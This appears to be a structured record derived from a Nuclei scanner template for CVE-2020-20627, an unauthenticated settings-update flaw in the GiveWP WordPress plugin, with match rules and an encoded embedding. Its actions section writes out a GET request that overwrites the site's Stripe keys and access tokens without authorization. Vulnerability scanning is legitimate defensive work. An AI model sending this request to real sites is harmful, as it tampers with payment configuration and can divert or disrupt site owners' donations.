# Slot: af04c929dbbd2bcd
## Domain
security/nuclei/medium

## Invariant
GiveWP - Missing Authorization to Settings Update

## Context
tags: cve, cve2020, wp, wordpress, wp-plugin, givewp, unauth, intrusive, vkev, vuln
cwe: CWE-306
provenance: nuclei-templates/http/cves/2020/CVE-2020-20627.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-admin/admin-post.php?page=give-settings&stripe_publishable_key={{stripe_publishable_key}}&stripe_publishable_key_test={{stripe_publishable_key_test}}&stripe_user_id={{stripe_user_id}}&stripe_access_token={{stripe_access_token}}&stripe_access_token_test={{stripe_access_token_test}}&connected=1']
- mimic:http_request method=GET paths=['{{BaseURL}}']

## Gate
- dsl part=body values=['status_code == 200', 'len(body) == 0'] cond=and
- word part=body values=['/wp-content/plugins/give/', '"base_country":', '"stripe_card_update":', '"stripe_account_id":"{{stripe_user_id}}"'] cond=and
- word part=content_type values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
9N8L6Q778RHxCRABBwYGBwL56AQSBgz55Ar78/7NA+wA+RD/8/kAFgsO+PYD+hYA/fAh+AYhHfcYC/UD+v+3G/wK9ez9+Pj7CQ0TEQX8FPgDFfv8B/YGCxgE8+QiAtf+E/nIf+MD7OgaA+Px9ggIBwPn+PEACgv+E/YPCPIOERMIE/oCDf8G8QcEGvL9Bfn19yzfIwL6+CTn/vsMBwYHBQgA5h/61gAT9v30/gTxDQP9Ggoc5/7nDf8KAf0RIOvl3+0ZBvL5D+QbBAj+2wL87Rb9/wYA/OIJ6RETC/YX+Y/4/APr6wX46BsZH/r8CQQg8vsG9/b/4/sLKQ734Pgi+8IPEOMMEwUEAQbnFAD+CRIQ9wz9HRYD8g3+Bwf++/QM7wPoM+3fEP0D/AT79fPz+fUF+wYnAf8VC/Xs+/EY8qf4GRHmAxHZ3evxF/UGFA///f73/Qc1EPD+FggVAefoGAUGAAj9Af7vCwP9++8RFRgWCvsWAQcDEd3yCf32CAD1

## Metadata
- source: marked
- severity: medium
